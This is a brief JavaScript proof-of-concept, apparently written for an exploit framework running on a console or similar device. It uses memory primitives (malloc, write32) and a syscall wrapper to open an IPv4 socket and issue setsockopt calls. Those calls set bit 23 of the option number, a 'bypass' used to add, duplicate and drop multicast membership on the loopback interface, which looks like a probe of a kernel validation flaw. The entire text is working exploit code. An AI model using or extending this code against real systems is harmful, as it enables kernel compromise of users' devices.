// IPv4 membership with imr_interface=127.0.0.1 via the bit-23 bypass.
function poc_run() {
  const t = native_context.targets;
  const mr = malloc(8);
  write32(mr, 0x010000e0);  // 224.0.0.1
  write32(mr + 4, 0x0100007f); // 127.0.0.1 (lo0)
  return [
    { rax: 0x61, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock4' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 12, mr, 8], tag: 'add_normal' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_bypass' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'add_dup' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000d, mr, 8], tag: 'drop_bypass' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
